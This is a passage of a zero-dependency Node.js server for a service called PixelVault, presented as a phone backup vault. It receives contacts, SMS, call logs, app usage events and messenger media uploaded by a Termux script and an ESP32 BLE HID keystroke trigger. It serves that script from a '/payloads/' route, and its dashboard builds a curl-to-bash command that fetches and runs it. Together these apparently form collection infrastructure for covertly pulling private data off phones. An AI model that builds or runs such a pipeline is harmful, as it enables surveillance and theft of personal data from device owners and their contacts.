/**
 * server.js — Zero-Dependency Node.js Server for PixelVault (GoDaddy Airo App)
 * ============================================================================
 * Designed to deploy cleanly on GoDaddy's Node.js hosting (afforise.com)
 * with zero external npm dependencies and instant startup on process.env.PORT.
 *
 * Compatible with client/backup.sh and ESP32 BLE HID trigger:
 *   - GET  /health
 *   - GET/POST /login, /signup, GET /logout
 *   - GET  /                     (Dashboard)
 *   - GET  /viewer               (Data & Recovery Explorer)
 *   - GET  /files                (Media Gallery)
 *   - GET  /report               (Audit Report JSON / HTML)
 *   - GET  /download/<path>      (User-scoped file download)
 *   - GET  /api/preview/<path>   (JSON / text preview)
 *   - POST /upload               (Multipart upload + SHA-256 verification)
 *   - POST /upload/json          (JSON upload + contact cleanup + .vcf)
 *   - POST /api/progress         (Live upload progress from backup.sh)
 *   - GET  /api/status           (Live status for dashboard)
 *   - POST /account/rotate-token
 *   - POST /account/delete-all
 *   - GET  /payloads/<filename>  (Serves client/backup.sh)
 *   - GET  /apk/<filename>       (Serves client/apk/*)
 */

'use strict';

const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const url = require('url');

const PORT = parseInt(process.env.PORT || '3000', 10);
const HOST = process.env.HOST || '0.0.0.0';
const BASE_DIR = path.resolve(__dirname, '..');
const BACKUP_DIR = path.resolve(process.env.BACKUP_DIR || path.join(BASE_DIR, 'backups'));
const PAYLOAD_DIR = path.join(BASE_DIR, 'esp32', 'client');
const APK_DIR = path.join(BASE_DIR, 'esp32', 'client', 'apk');
const USERS_FILE = path.join(__dirname, 'users.json');
const SECRET_FILE = path.join(__dirname, '.secret_key');
const PUBLIC_URL = (process.env.PUBLIC_URL || '').replace(/\/+$/, '');
const MAX_FILE_BYTES = 500 * 1024 * 1024;

const FILE_CATEGORY_DIRS = {
  DCIM: 'camera_dcim',
  Pictures: 'pictures',
  Screenshots: 'screenshots',
  Wallpapers: 'wallpapers',
  Movies: 'videos',
  Audio: 'audio',
  Ringtones: 'ringtones',
  WhatsApp: 'whatsapp',
  Telegram: 'telegram',
  Downloads: 'downloads',
  Documents: 'documents',
  Archives: 'archives',
  Ebooks: 'ebooks',
  Other: 'other',
  contacts: 'contacts',
  APKs: 'apks',
  Recovery: 'recovery',
  Recovery_Photos: 'recovery/photos',
  Recovery_Videos: 'recovery/videos',
  Activity_Logs: 'activity_logs',
};

const JSON_CATEGORY_DIRS = {
  contacts: 'contacts',
  sms: 'sms',
  mms: 'sms',
  call_logs: 'call_logs',
  device_info: 'device_info',
  alarms_clock: 'alarms_clock',
  apps: 'apps',
  activity_logs: 'activity_logs',
  app_usage_events: 'activity_logs',
};

const ALL_SUBDIRS = Array.from(new Set([
  ...Object.values(FILE_CATEGORY_DIRS),
  ...Object.values(JSON_CATEGORY_DIRS),
]));

const ALLOWED_EXTS = new Set([
  '.jpg', '.jpeg', '.png', '.webp', '.heic', '.gif', '.bmp', '.tiff', '.tif', '.dng', '.raw', '.cr2', '.nef',
  '.mp4', '.mov', '.avi', '.mkv', '.3gp', '.m4v', '.webm', '.ts', '.flv',
  '.mp3', '.m4a', '.wav', '.flac', '.aac', '.ogg', '.opus', '.wma', '.amr', '.3ga', '.m4b',
  '.pdf', '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx', '.txt', '.csv', '.md', '.json', '.xml', '.vcf',
  '.zip', '.tar', '.gz', '.7z', '.rar', '.azw3', '.fb2', '.djvu', '.obf', '.mbtiles',
  '.apk', '.xapk',
]);

const MIME_MAP = {
  '.jpg': 'image/jpeg', '.jpeg': 'image/jpeg', '.png': 'image/png', '.webp': 'image/webp',
  '.gif': 'image/gif', '.bmp': 'image/bmp', '.heic': 'image/heic',
  '.mp4': 'video/mp4', '.mov': 'video/quicktime', '.webm': 'video/webm', '.3gp': 'video/3gpp',
  '.mp3': 'audio/mpeg', '.m4a': 'audio/mp4', '.wav': 'audio/wav', '.ogg': 'audio/ogg',
  '.json': 'application/json', '.txt': 'text/plain; charset=utf-8', '.sh': 'text/plain; charset=utf-8',
  '.pdf': 'application/pdf', '.vcf': 'text/vcard', '.apk': 'application/vnd.android.package-archive',
};

fs.mkdirSync(path.join(BACKUP_DIR, 'users'), { recursive: true });
fs.mkdirSync(path.join(BACKUP_DIR, 'reports'), { recursive: true });
fs.mkdirSync(path.dirname(USERS_FILE), { recursive: true });

// ── Secret key ────────────────────────────────────────────────────────────────
let SECRET_KEY = process.env.SECRET_KEY || '';
if (!SECRET_KEY) {
  if (fs.existsSync(SECRET_FILE)) {
    SECRET_KEY = fs.readFileSync(SECRET_FILE, 'utf8').trim();
  } else {
    SECRET_KEY = crypto.randomBytes(32).toString('hex');
    try { fs.writeFileSync(SECRET_FILE, SECRET_KEY, 'utf8'); } catch (_) {}
  }
}

// ── Users & Password Hashing ──────────────────────────────────────────────────
function loadUsers() {
  try {
    if (!fs.existsSync(USERS_FILE)) return {};
    const data = JSON.parse(fs.readFileSync(USERS_FILE, 'utf8'));
    return data && typeof data === 'object' ? data : {};
  } catch (_) {
    return {};
  }
}

function saveUsers(users) {
  const tmp = USERS_FILE + '.tmp';
  fs.writeFileSync(tmp, JSON.stringify(users, null, 2), 'utf8');
  fs.renameSync(tmp, USERS_FILE);
}

function hashPassword(pw) {
  const salt = crypto.randomBytes(16).toString('hex');
  const hash = crypto.scryptSync(pw, salt, 64).toString('hex');
  return `nodescrypt:${salt}:${hash}`;
}

function verifyPassword(stored, pw) {
  if (!stored || !pw) return false;
  if (stored.startsWith('nodescrypt:')) {
    const [, salt, hash] = stored.split(':');
    if (!salt || !hash) return false;
    const derived = crypto.scryptSync(pw, salt, 64);
    const expected = Buffer.from(hash, 'hex');
    if (derived.length !== expected.length) return false;
    return crypto.timingSafeEqual(derived, expected);
  }
  return false;
}

function signSession(username, userId) {
  const payload = Buffer.from(JSON.stringify({ u: username, id: userId, t: Date.now() })).toString('base64url');
  const sig = crypto.createHmac('sha256', SECRET_KEY).update(payload).digest('base64url');
  return `${payload}.${sig}`;
}

function parseSession(cookieHeader) {
  if (!cookieHeader) return null;
  const parts = cookieHeader.split(';');
  for (const part of parts) {
    const idx = part.indexOf('=');
    if (idx === -1) continue;
    const k = part.slice(0, idx).trim();
    const v = part.slice(idx + 1).trim();
    if (k !== 'pv_session') continue;
    const dot = v.indexOf('.');
    if (dot === -1) return null;
    const payload = v.slice(0, dot);
    const sig = v.slice(dot + 1);
    const expected = crypto.createHmac('sha256', SECRET_KEY).update(payload).digest('base64url');
    if (sig.length !== expected.length) return null;
    if (!crypto.timingSafeEqual(Buffer.from(sig), Buffer.from(expected))) return null;
    try {
      const obj = JSON.parse(Buffer.from(payload, 'base64url').toString('utf8'));
      const users = loadUsers();
      const info = users[obj.u];
      if (info && info.user_id === obj.id) {
        return { username: obj.u, ...info };
      }
    } catch (_) {}
  }
  return null;
}

function findUserByToken(token) {
  if (!token) return null;
  const users = loadUsers();
  for (const [username, info] of Object.entries(users)) {
    const bt = info.backup_token || '';
    if (bt && bt.length === token.length && crypto.timingSafeEqual(Buffer.from(bt), Buffer.from(token))) {
      return { username, ...info };
    }
  }
  return null;
}

function userRoot(userId) {
  const root = path.resolve(BACKUP_DIR, 'users', userId);
  fs.mkdirSync(path.join(root, 'reports'), { recursive: true });
  return root;
}

function safeName(name) {
  return path.basename(String(name || 'file')).replace(/[^\w.\-]/g, '_').replace(/^\.+/, '') || 'file';
}

function esc(s) {
  return String(s || '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');
}

function sendJson(res, status, obj) {
  const body = JSON.stringify(obj);
  res.writeHead(status, {
    'Content-Type': 'application/json; charset=utf-8',
    'Cache-Control': 'no-store',
  });
  res.end(body);
}

function sendHtml(res, status, html, extraHeaders = {}) {
  res.writeHead(status, {
    'Content-Type': 'text/html; charset=utf-8',
    'Cache-Control': 'no-store',
    ...extraHeaders,
  });
  res.end(html);
}

function redirect(res, loc, extraHeaders = {}) {
  res.writeHead(302, { Location: loc, ...extraHeaders });
  res.end();
}

function readBodyBuffer(req, maxBytes = MAX_FILE_BYTES + 2 * 1024 * 1024) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    let total = 0;
    req.on('data', (chunk) => {
      total += chunk.length;
      if (total > maxBytes) {
        reject(new Error('Payload too large'));
        req.destroy();
        return;
      }
      chunks.push(chunk);
    });
    req.on('end', () => resolve(Buffer.concat(chunks)));
    req.on('error', reject);
  });
}

function parseMultipart(buffer, contentType) {
  const m = /boundary=(?:"([^"]+)"|([^;]+))/i.exec(contentType || '');
  if (!m) return { fields: {}, file: null };
  const boundary = Buffer.from(`--${m[1] || m[2]}`);
  const fields = {};
  let file = null;
  let start = buffer.indexOf(boundary);
  while (start !== -1) {
    start += boundary.length;
    if (buffer[start] === 45 && buffer[start + 1] === 45) break; // --
    if (buffer[start] === 13 && buffer[start + 1] === 10) start += 2;
    const next = buffer.indexOf(boundary, start);
    if (next === -1) break;
    const part = buffer.subarray(start, next - 2); // strip trailing \r\n
    const hdrEnd = part.indexOf(Buffer.from('\r\n\r\n'));
    if (hdrEnd !== -1) {
      const hdrText = part.subarray(0, hdrEnd).toString('utf8');
      const body = part.subarray(hdrEnd + 4);
      const nameM = /name="([^"]+)"/i.exec(hdrText);
      const fileM = /filename="([^"]*)"/i.exec(hdrText);
      if (nameM) {
        if (fileM) {
          file = { field: nameM[1], filename: fileM[1], data: body };
        } else {
          fields[nameM[1]] = body.toString('utf8');
        }
      }
    }
    start = next;
  }
  return { fields, file };
}

function loadManifest(root) {
  const mp = path.join(root, 'reports', 'sha256_manifest.txt');
  const idx = new Map();
  if (!fs.existsSync(mp)) return idx;
  const lines = fs.readFileSync(mp, 'utf8').split(/\r?\n/);
  for (const ln of lines) {
    const t = ln.trim();
    if (!t || t.startsWith('#')) continue;
    const parts = t.split(/\s+/, 2);
    if (parts.length === 2) idx.set(parts[0], parts[1]);
  }
  return idx;
}

function appendManifest(root, sha, relPath) {
  const mp = path.join(root, 'reports', 'sha256_manifest.txt');
  fs.mkdirSync(path.dirname(mp), { recursive: true });
  fs.appendFileSync(mp, `${sha}  ${relPath}\n`, 'utf8');
  const gmp = path.join(BACKUP_DIR, 'reports', 'sha256_manifest.txt');
  if (path.resolve(gmp) !== path.resolve(mp)) {
    fs.appendFileSync(gmp, `${sha}  ${path.basename(root)}/${relPath}\n`, 'utf8');
  }
}

function collectGroups(root) {
  const groups = {};
  let totalFiles = 0;
  let totalBytes = 0;
  for (const sub of ALL_SUBDIRS) {
    const d = path.join(root, sub);
    if (!fs.existsSync(d)) {
      groups[sub] = { count: 0, size_bytes: 0, size_mb: 0, files: [] };
      continue;
    }
    const entries = fs.readdirSync(d, { withFileTypes: true }).filter((e) => e.isFile());
    let sz = 0;
    const names = [];
    for (const e of entries) {
      const st = fs.statSync(path.join(d, e.name));
      sz += st.size;
      names.push(e.name);
    }
    names.sort().reverse();
    groups[sub] = {
      count: entries.length,
      size_bytes: sz,
      size_mb: Math.round((sz / 1048576) * 100) / 100,
      files: names.slice(0, 10),
    };
    totalFiles += entries.length;
    totalBytes += sz;
  }
  return { groups, totalFiles, totalMb: Math.round((totalBytes / 1048576) * 10) / 10 };
}

function cleanContacts(data) {
  const norm = (s) => {
    const d = String(s || '').replace(/\D/g, '');
    return d.length >= 10 ? d.slice(-10) : d;
  };
  const phoneLike = (s) => /^\+?[\d\s\-().]{5,}$/.test(String(s || '').trim());
  const names = {};
  for (const c of data) {
    if (!c || typeof c !== 'object') continue;
    const n = String(c.name || '').trim();
    const k = norm(c.number);
    if (k && n && !phoneLike(n) && !names[k]) names[k] = n;
  }
  const seen = new Set();
  const out = [];
  for (const c of data) {
    if (!c || typeof c !== 'object') continue;
    let n = String(c.name || '').trim();
    const num = String(c.number || '').trim();
    const k = norm(num);
    if (!n || phoneLike(n)) n = names[k] || 'Unknown';
    const dk = `${n.toLowerCase()}|${k || num}`;
    if (seen.has(dk)) continue;
    seen.add(dk);
    out.push({ name: n, number: num });
  }
  out.sort((a, b) => (a.name === 'Unknown') - (b.name === 'Unknown') || a.name.localeCompare(b.name));
  return out;
}

function writeVcf(contacts, dest) {
  const lines = [];
  for (const c of contacts) {
    const name = c.name || 'Unknown';
    const parts = name.split(' ');
    const given = parts[0] || '';
    const family = parts.length > 1 ? parts.slice(1).join(' ') : '';
    lines.push('BEGIN:VCARD', 'VERSION:3.0', `FN:${name}`, `N:${family};${given};;;`);
    if (c.number) lines.push(`TEL;TYPE=CELL:${c.number}`);
    lines.push('END:VCARD', '');
  }
  fs.writeFileSync(dest, lines.join('\r\n'), 'utf8');
}

function tsStamp() {
  const d = new Date();
  const p = (n) => String(n).padStart(2, '0');
  return `${d.getFullYear()}${p(d.getMonth() + 1)}${p(d.getDate())}_${p(d.getHours())}${p(d.getMinutes())}${p(d.getSeconds())}`;
}

function getBaseUrl(req) {
  if (PUBLIC_URL) return PUBLIC_URL;
  const proto = (req.headers['x-forwarded-proto'] || 'https').split(',')[0].trim();
  const host = (req.headers['x-forwarded-host'] || req.headers.host || 'afforise.com').split(',')[0].trim();
  return `${proto}://${host}`;
}

// ── Minimal Clean HTML Views ──────────────────────────────────────────────────
const BASE_CSS = `
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;background:#f8fafc;color:#0f172a;min-height:100vh}
.top{background:#0f172a;color:#fff;padding:14px 24px;display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:10px}
.brand{font-weight:700;font-size:1.05rem;color:#fff;text-decoration:none}
.nav{display:flex;gap:8px;flex-wrap:wrap;align-items:center}
.btn{display:inline-block;padding:7px 13px;border-radius:7px;font-size:.82rem;font-weight:600;text-decoration:none;border:none;cursor:pointer;background:#e2e8f0;color:#0f172a}
.btn-primary{background:#2563eb;color:#fff}
.btn-dark{background:rgba(255,255,255,.12);color:#fff}
.btn-danger{background:#dc2626;color:#fff}
.wrap{max-width:1180px;margin:0 auto;padding:24px}
.card{background:#fff;border:1px solid #e2e8f0;border-radius:12px;padding:18px;margin-bottom:16px}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(210px,1fr));gap:12px}
.stats{display:grid;grid-template-columns:repeat(auto-fit,minmax(190px,1fr));gap:12px;margin-bottom:16px}
.lbl{font-size:.72rem;text-transform:uppercase;color:#64748b;font-weight:700}
.val{font-size:1.55rem;font-weight:800;margin-top:4px}
.mono{font-family:ui-monospace,SFMono-Regular,Menlo,monospace}
.cmd{background:#0f172a;color:#e2e8f0;padding:10px 12px;border-radius:8px;font-size:.76rem;overflow-x:auto;white-space:nowrap}
input{width:100%;padding:9px 11px;border:1px solid #cbd5e1;border-radius:8px;font-size:.9rem;margin-bottom:12px}
.err{background:#fef2f2;color:#b91c1c;border:1px solid #fecaca;padding:8px 10px;border-radius:8px;font-size:.82rem;margin-bottom:12px}
`;

function renderAuth(mode, error = '') {
  const isSignup = mode === 'signup';
  return `<!DOCTYPE html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>${isSignup ? 'Create Account' : 'Sign In'} · PixelVault</title><style>${BASE_CSS}
body{display:flex;align-items:center;justify-content:center;background:#0f172a;padding:16px}
.box{background:#fff;padding:30px;border-radius:14px;width:100%;max-width:390px}
</style></head><body><div class="box">
<h1 style="font-size:1.3rem;margin-bottom:4px">PixelVault</h1>
<p style="font-size:.84rem;color:#64748b;margin-bottom:18px">${isSignup ? 'Create your isolated backup vault' : 'Sign in to your private backup vault'}</p>
${error ? `<div class="err">${esc(error)}</div>` : ''}
<form method="POST" action="${isSignup ? '/signup' : '/login'}">
<label style="font-size:.8rem;font-weight:600;display:block;margin-bottom:4px">Username</label>
<input name="username" required placeholder="e.g. darshak" autocomplete="username">
<label style="font-size:.8rem;font-weight:600;display:block;margin-bottom:4px">Password</label>
<input name="password" type="password" required placeholder="Min 6 characters">
<button class="btn btn-primary" style="width:100%;padding:10px" type="submit">${isSignup ? 'Create Account' : 'Sign In'}</button>
</form>
<p style="text-align:center;margin-top:14px;font-size:.82rem;color:#64748b">
${isSignup ? 'Already have an account? <a href="/login">Sign in</a>' : 'New here? <a href="/signup">Create account</a>'}
</p></div></body></html>`;
}

function renderTopbar(user) {
  return `<header class="top">
<a class="brand" href="/">PixelVault · afforise.com</a>
<nav class="nav">
  <a class="btn btn-dark" href="/">Overview</a>
  <a class="btn btn-dark" href="/viewer">Explorer</a>
  <a class="btn btn-dark" href="/files">Gallery</a>
  <a class="btn btn-dark" href="/report">Report</a>
  <a class="btn btn-dark" href="/logout">Sign Out (${esc(user.username)})</a>
</nav></header>`;
}

// ── Request Handler ───────────────────────────────────────────────────────────
const server = http.createServer(async (req, res) => {
  try {
    const parsed = url.parse(req.url, true);
    const pathname = decodeURIComponent(parsed.pathname || '/');
    const method = req.method || 'GET';

    // Public health check (must ALWAYS succeed for GoDaddy health probe)
    if (pathname === '/health') {
      return sendJson(res, 200, { status: 'ok', runtime: 'node', max_file_mb: 500 });
    }

    // Serve Termux backup script & APKs
    if (method === 'GET' && pathname.startsWith('/payloads/')) {
      const fn = safeName(pathname.slice('/payloads/'.length));
      const fp = path.join(PAYLOAD_DIR, fn);
      if (!fs.existsSync(fp)) return sendJson(res, 404, { error: 'Not found' });
      res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
      return fs.createReadStream(fp).pipe(res);
    }

    if (method === 'GET' && pathname.startsWith('/apk/')) {
      const fn = safeName(pathname.slice('/apk/'.length));
      const fp = path.join(APK_DIR, fn);
      if (!fs.existsSync(fp)) return sendJson(res, 404, { error: 'Not found' });
      res.writeHead(200, {
        'Content-Type': 'application/vnd.android.package-archive',
        'Content-Disposition': `attachment; filename="${fn}"`,
      });
      return fs.createReadStream(fp).pipe(res);
    }

    // Auth routes
    if (pathname === '/login') {
      if (method === 'GET') return sendHtml(res, 200, renderAuth('login'));
      if (method === 'POST') {
        const raw = (await readBodyBuffer(req, 64 * 1024)).toString('utf8');
        const params = new URLSearchParams(raw);
        const u = (params.get('username') || '').trim().toLowerCase();
        const p = params.get('password') || '';
        const users = loadUsers();
        const info = users[u];
        if (info && verifyPassword(info.password_hash, p)) {
          const tok = signSession(u, info.user_id);
          return redirect(res, '/', {
            'Set-Cookie': `pv_session=${tok}; HttpOnly; SameSite=Lax; Path=/; Max-Age=604800`,
          });
        }
        return sendHtml(res, 200, renderAuth('login', 'Invalid username or password.'));
      }
    }

    if (pathname === '/signup') {
      if (method === 'GET') return sendHtml(res, 200, renderAuth('signup'));
      if (method === 'POST') {
        const raw = (await readBodyBuffer(req, 64 * 1024)).toString('utf8');
        const params = new URLSearchParams(raw);
        const u = (params.get('username') || '').trim().toLowerCase();
        const p = params.get('password') || '';
        if (!/^[a-z0-9_-]{3,32}$/.test(u)) {
          return sendHtml(res, 200, renderAuth('signup', 'Username must be 3-32 chars (a-z, 0-9, _, -).'));
        }
        if (p.length < 6) {
          return sendHtml(res, 200, renderAuth('signup', 'Password must be at least 6 characters.'));
        }
        const users = loadUsers();
        if (users[u]) return sendHtml(res, 200, renderAuth('signup', 'Username already exists.'));
        const uid = 'u_' + crypto.randomBytes(6).toString('hex');
        users[u] = {
          user_id: uid,
          password_hash: hashPassword(p),
          backup_token: crypto.randomBytes(18).toString('base64url'),
          created_at: new Date().toISOString(),
        };
        saveUsers(users);
        userRoot(uid);
        const tok = signSession(u, uid);
        return redirect(res, '/', {
          'Set-Cookie': `pv_session=${tok}; HttpOnly; SameSite=Lax; Path=/; Max-Age=604800`,
        });
      }
    }

    if (pathname === '/logout') {
      return redirect(res, '/login', { 'Set-Cookie': 'pv_session=; HttpOnly; Path=/; Max-Age=0' });
    }

    // Token-authenticated upload routes (called by Termux backup.sh)
    if (method === 'POST' && (pathname === '/upload' || pathname === '/upload/json' || pathname === '/api/progress')) {
      const tok = String(req.headers['x-backup-token'] || '').trim();
      const user = findUserByToken(tok);
      if (!user) return sendJson(res, 401, { ok: false, error: 'Unauthorized — valid X-Backup-Token required' });
      const root = userRoot(user.user_id);

      if (pathname === '/api/progress') {
        const body = JSON.parse((await readBodyBuffer(req, 64 * 1024)).toString('utf8') || '{}');
        const sp = path.join(root, 'reports', 'live_status.json');
        fs.writeFileSync(sp, JSON.stringify({
          status: String(body.status || 'running'),
          phase: String(body.phase || ''),
          current_file: String(body.current_file || ''),
          uploaded: parseInt(body.uploaded || 0, 10) || 0,
          skipped: parseInt(body.skipped || 0, 10) || 0,
          failed: parseInt(body.failed || 0, 10) || 0,
          updated_at: new Date().toISOString(),
        }));
        return sendJson(res, 200, { ok: true });
      }

      if (pathname === '/upload/json') {
        const body = JSON.parse((await readBodyBuffer(req, 50 * 1024 * 1024)).toString('utf8') || '{}');
        const category = String(body.category || '').trim().toLowerCase();
        if (!category || body.data === undefined) return sendJson(res, 400, { ok: false, error: 'Missing category or data' });
        let data = body.data;
        if (category === 'contacts' && Array.isArray(data)) data = cleanContacts(data);
        const subdir = JSON_CATEGORY_DIRS[category] || 'other';
        const ts = tsStamp();
        const fname = `${category}_${ts}.json`;
        const dest = path.join(root, subdir, fname);
        fs.mkdirSync(path.dirname(dest), { recursive: true });
        const payload = {
          category,
          device: body.device || 'unknown',
          received_at: new Date().toISOString(),
          count: Array.isArray(data) ? data.length : 1,
          data,
        };
        const content = JSON.stringify(payload, null, 2);
        fs.writeFileSync(dest, content, 'utf8');
        if (category === 'contacts' && Array.isArray(data) && data.length) {
          writeVcf(data, path.join(root, subdir, `contacts_${ts}.vcf`));
        }
        const sha = crypto.createHash('sha256').update(content).digest('hex');
        appendManifest(root, sha, `${subdir}/${fname}`);
        return sendJson(res, 200, { ok: true, saved: fname, category: subdir, count: payload.count, sha256: sha });
      }

      // Multipart file upload
      const rawBuf = await readBodyBuffer(req);
      const { fields, file } = parseMultipart(rawBuf, req.headers['content-type'] || '');
      if (!file || !file.filename) return sendJson(res, 400, { ok: false, error: 'Missing file' });
      const clientSha = String(fields.sha256 || '').trim().toLowerCase();
      if (!/^[0-9a-f]{64}$/.test(clientSha)) return sendJson(res, 400, { ok: false, error: 'Invalid sha256' });
      const ext = path.extname(file.filename).toLowerCase();
      if (!ALLOWED_EXTS.has(ext)) return sendJson(res, 415, { ok: false, error: `Unsupported extension: ${ext}` });
      const manifest = loadManifest(root);
      if (manifest.has(clientSha)) {
        return sendJson(res, 200, { ok: true, duplicate: true, saved: manifest.get(clientSha) });
      }
      const serverSha = crypto.createHash('sha256').update(file.data).digest('hex');
      if (serverSha !== clientSha) return sendJson(res, 422, { ok: false, error: 'SHA-256 mismatch' });
      const subdir = FILE_CATEGORY_DIRS[String(fields.category || 'Other').trim()] || 'other';
      const stored = `${tsStamp()}_${crypto.randomBytes(4).toString('hex')}_${safeName(file.filename)}`;
      const dest = path.join(root, subdir, stored);
      fs.mkdirSync(path.dirname(dest), { recursive: true });
      fs.writeFileSync(dest, file.data);
      appendManifest(root, serverSha, `${subdir}/${stored}`);
      return sendJson(res, 200, { ok: true, saved: stored, category: subdir, sha256: serverSha });
    }

    // Session-protected routes
    const user = parseSession(req.headers.cookie || '');
    if (!user) {
      if (pathname.startsWith('/api/')) return sendJson(res, 401, { ok: false, error: 'Unauthorized' });
      return redirect(res, '/login');
    }
    const root = userRoot(user.user_id);

    if (method === 'POST' && pathname === '/account/rotate-token') {
      const users = loadUsers();
      if (users[user.username]) {
        users[user.username].backup_token = crypto.randomBytes(18).toString('base64url');
        saveUsers(users);
      }
      return redirect(res, '/');
    }

    if (method === 'POST' && pathname === '/account/delete-all') {
      if (fs.existsSync(root)) fs.rmSync(root, { recursive: true, force: true });
      fs.mkdirSync(path.join(root, 'reports'), { recursive: true });
      return redirect(res, '/?deleted=1');
    }

    if (pathname === '/api/status') {
      const sp = path.join(root, 'reports', 'live_status.json');
      if (!fs.existsSync(sp)) return sendJson(res, 200, { status: 'idle', active: false });
      try {
        const d = JSON.parse(fs.readFileSync(sp, 'utf8'));
        const age = (Date.now() - Date.parse(d.updated_at || '')) / 1000;
        d.active = d.status === 'running' && age < 120;
        return sendJson(res, 200, d);
      } catch (_) {
        return sendJson(res, 200, { status: 'idle', active: false });
      }
    }

    if (pathname === '/report') {
      const { groups, totalFiles, totalMb } = collectGroups(root);
      const rep = { user: user.username, user_id: user.user_id, generated: new Date().toISOString(), totals: { files: totalFiles, size_mb: totalMb }, categories: groups };
      return sendJson(res, 200, rep);
    }

    if (pathname.startsWith('/download/')) {
      const rel = pathname.slice('/download/'.length);
      if (rel.includes('..') || rel.startsWith('/')) return sendJson(res, 400, { error: 'Bad path' });
      const target = path.resolve(root, rel);
      if (!target.startsWith(root + path.sep) || !fs.existsSync(target) || !fs.statSync(target).isFile()) {
        return sendJson(res, 404, { error: 'Not found' });
      }
      const ext = path.extname(target).toLowerCase();
      res.writeHead(200, {
        'Content-Type': MIME_MAP[ext] || 'application/octet-stream',
        'Content-Disposition': `attachment; filename="${path.basename(target)}"`,
      });
      return fs.createReadStream(target).pipe(res);
    }

    if (pathname.startsWith('/api/preview/')) {
      const rel = pathname.slice('/api/preview/'.length);
      const target = path.resolve(root, rel);
      if (!target.startsWith(root + path.sep) || !fs.existsSync(target)) return sendJson(res, 404, { error: 'Not found' });
      const txt = fs.readFileSync(target, 'utf8');
      if (target.endsWith('.json')) {
        try { return sendJson(res, 200, JSON.parse(txt)); } catch (_) {}
      }
      return sendJson(res, 200, { text: txt.slice(0, 50000) });
    }

    if (pathname === '/viewer') {
      const { groups } = collectGroups(root);
      const selected = String(parsed.query.category || 'camera_dcim');
      const items = (groups[selected] && groups[selected].files) || [];
      const navHtml = ALL_SUBDIRS.map((sub) => `<a class="btn" style="font-size:.74rem;padding:5px 9px;${sub === selected ? 'background:#2563eb;color:#fff' : ''}" href="/viewer?category=${encodeURIComponent(sub)}">${esc(sub)} (${(groups[sub] || { count: 0 }).count})</a>`).join(' ');
      const listHtml = items.length
        ? items.map((fn) => `<div style="display:flex;justify-content:space-between;padding:8px 0;border-bottom:1px solid #e2e8f0"><span class="mono" style="font-size:.8rem">${esc(fn)}</span><a href="/download/${esc(selected)}/${esc(fn)}" download>Download</a></div>`).join('')
        : '<p style="color:#64748b;font-size:.86rem">No files in this category yet.</p>';
      return sendHtml(res, 200, `<!DOCTYPE html><html><head><meta charset="utf-8"><title>Explorer · PixelVault</title><style>${BASE_CSS}</style></head><body>${renderTopbar(user)}<main class="wrap"><div class="card"><div style="display:flex;gap:6px;flex-wrap:wrap">${navHtml}</div></div><div class="card"><h2 style="font-size:1.1rem;margin-bottom:12px">${esc(selected)}</h2>${listHtml}</div></main></body></html>`);
    }

    if (pathname === '/files') {
      const { groups } = collectGroups(root);
      const mediaDirs = ['camera_dcim', 'pictures', 'screenshots', 'wallpapers', 'whatsapp', 'recovery/photos'];
      const imgs = [];
      for (const d of mediaDirs) {
        for (const fn of ((groups[d] && groups[d].files) || [])) {
          if (/\.(jpe?g|png|webp|gif)$/i.test(fn)) imgs.push({ d, fn });
        }
      }
      const grid = imgs.length
        ? imgs.map(({ d, fn }) => `<div class="card" style="padding:8px"><img src="/download/${esc(d)}/${esc(fn)}" style="width:100%;height:150px;object-fit:cover;border-radius:6px"><div class="mono" style="font-size:.7rem;margin-top:6px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">${esc(fn)}</div></div>`).join('')
        : '<p style="color:#64748b">No photos received yet.</p>';
      return sendHtml(res, 200, `<!DOCTYPE html><html><head><meta charset="utf-8"><title>Gallery · PixelVault</title><style>${BASE_CSS}</style></head><body>${renderTopbar(user)}<main class="wrap"><h1 style="font-size:1.25rem;margin-bottom:14px">Media Gallery</h1><div class="grid">${grid}</div></main></body></html>`);
    }

    // Dashboard (/)
    const { groups, totalFiles, totalMb } = collectGroups(root);
    const baseUrl = getBaseUrl(req);
    const cmd = `SERVER_URL="${baseUrl}" BACKUP_TOKEN="${user.backup_token}" bash <(curl -fsSL "${baseUrl}/payloads/backup.sh") --menu`;
    const activeCats = Object.values(groups).filter((g) => g.count > 0).length;
    const cards = Object.entries(groups).map(([sub, info]) => `<div class="card" style="margin:0"><div class="lbl">${esc(sub.replace('_', ' '))}</div><div class="val">${info.count}</div><div style="font-size:.78rem;color:#64748b;margin-top:2px">${info.size_mb} MB</div><div style="margin-top:8px"><a href="/viewer?category=${encodeURIComponent(sub)}" style="font-size:.78rem;color:#2563eb;text-decoration:none;font-weight:600">Open →</a></div></div>`).join('');

    return sendHtml(res, 200, `<!DOCTYPE html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>PixelVault · Dashboard</title><style>${BASE_CSS}</style></head><body>
${renderTopbar(user)}
<main class="wrap">
  <div class="stats">
    <div class="card" style="margin:0"><div class="lbl">Account</div><div class="val" style="font-size:1.2rem">${esc(user.username)}</div></div>
    <div class="card" style="margin:0"><div class="lbl">Total Files</div><div class="val">${totalFiles}</div></div>
    <div class="card" style="margin:0"><div class="lbl">Storage Used</div><div class="val">${totalMb} MB</div></div>
    <div class="card" style="margin:0"><div class="lbl">Active Categories</div><div class="val">${activeCats}</div></div>
  </div>
  <div class="card">
    <div style="font-weight:700;font-size:.92rem;margin-bottom:6px">Termux Quick-Backup Command (or set BACKUP_TOKEN in ESP32)</div>
    <div class="cmd mono" id="cmd">${esc(cmd)}</div>
    <div style="display:flex;gap:8px;margin-top:10px;flex-wrap:wrap">
      <button class="btn btn-primary" onclick="navigator.clipboard.writeText(document.getElementById('cmd').innerText);this.innerText='Copied!'">Copy Command</button>
      <form method="POST" action="/account/rotate-token"><button class="btn" type="submit">Rotate Token</button></form>
